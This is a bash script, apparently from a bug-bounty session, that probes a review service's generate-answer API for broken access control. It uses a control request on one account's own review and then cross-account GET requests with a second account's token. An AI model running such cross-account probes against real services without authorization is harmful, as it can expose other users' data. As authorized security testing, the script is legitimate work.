#!/usr/bin/env bash
# step13_generate_answer.sh — Шаг 13 (ядро): контроль generate-answer с ТОЧНЫМ контрактом.
#
# Почему прошлый контроль не удался: в шаге 3 запрос шёл с complain=0/1 и получал
# 403 «Неверный статус ответа!». Из бандла (main.3e3265b5.js) стало видно:
#     async generateAnswer(e){return cf.get(`${this.path}generate-answer?review_id=${e}`, ...)}
# UI шлёт ТОЛЬКО review_id. Плюс гейты: право review.ai и тариф userPlan.plan.withAnswers.
# Значит complain в query мог ломать разбор, а не быть причиной 403.
#
# Порядок: контроль на СВОЁМ (три формата), затем атака на ЧУЖОМ.
# Только чтение (GET), без изменения состояния.
#
# Usage: bash _tools/step13_generate_answer.sh -> _session/_tmp/step13_ga.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step13_ga.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
RID=13386107     # свой отзыв ACC1 (есть answer, hidden/spam)
CMP=13395737     # свой отзыв-жалоба ACC1 (rating=0)

ga(){ # ga <token> <label> <path+query>
  printf -- '  %-46s ' "$2"
  curl -s -m 70 -g -H "Authorization: Bearer $1" -H "$H_BB" \
    "$API/$3" -o /tmp/ga2.json -w 'http=%{http_code} '
  python3 - <<'PY' | tee -a "$OUT"
import json
raw = open('/tmp/ga2.json', encoding='utf-8', errors='replace').read()
try:
    d = json.loads(raw)
except Exception:
    print(repr(raw[:200])); raise SystemExit
if isinstance(d, dict):
    msg = d.get('message')
    data = d.get('data')
    if isinstance(data, str):
        print(f"TEXT({len(data)}): {data[:160]!r}")
    elif data is not None:
        print(f"data={str(data)[:160]}")
    else:
        print(str(msg)[:160])
else:
    print(repr(d)[:160])
PY
  sleep 2
}

log "=== STEP13 GENERATE-ANSWER $(date -Is) ==="
log "отзыв ACC1=$RID, жалоба ACC1=$CMP. Атакующий=ACC2"
log ""
log "### K. КОНТРОЛЬ (ACC1 -> свой отзыв) — ищем формат, дающий генерацию"
ga "$T1" "K1 review_id only"                 "review/generate-answer?review_id=$RID"
ga "$T1" "K2 +complain=0"                    "review/generate-answer?review_id=$RID&complain=0"
ga "$T1" "K3 жалоба: review_id only"         "review/generate-answer?review_id=$CMP"
log ""
log "### A. АТАКА (ACC2 -> чужой отзыв ACC1)"
ga "$T2" "A1 review_id only (чужой)"         "review/generate-answer?review_id=$RID"
ga "$T2" "A2 чужой +complain=1"              "review/generate-answer?review_id=$RID&complain=1"
log ""
log "### B. ГРАНИЦА (ACC2 -> СВОЙ отзыв): есть ли у ACC2 фича вообще"
curl -s -m 40 -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/firm/index?per-page=50" -o /tmp/acc2f.json
ACC2_FIRM=$(python3 -c "
import json
d=json.load(open('/tmp/acc2f.json')); items=d if isinstance(d,list) else (d.get('data') or [])
ids=[]
for it in items:
    if it.get('isGroup'):
        ids+= [f.get('id') for f in (it.get('firms') or [])]
    else: ids.append(it.get('id'))
print(','.join(str(x) for x in ids if x))" 2>/dev/null)
log "фирмы ACC2: [$ACC2_FIRM]"
sleep 1
curl -s -m 40 -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/review/index?per-page=50" -o /tmp/acc2r.json -w '' 
ACC2_RID=$(python3 -c "
import json
d=json.load(open('/tmp/acc2r.json')); items=d if isinstance(d,list) else (d.get('data') or [])
print(items[0].get('id') if items else '')" 2>/dev/null)
log "свой отзыв ACC2: [$ACC2_RID]"
if [ -n "$ACC2_RID" ]; then
  sleep 1
  ga "$T2" "B1 ACC2 -> СВОЙ отзыв $ACC2_RID" "review/generate-answer?review_id=$ACC2_RID"
fi
log ""
log "ИНТЕРПРЕТАЦИЯ:"
log "  K* дал текст генерации -> контроль пройден, A* 403 = защита доказана"
log "  K* 403 у всех          -> фича недоступна тарифу/праву, атака НЕИНФОРМАТИВНА"
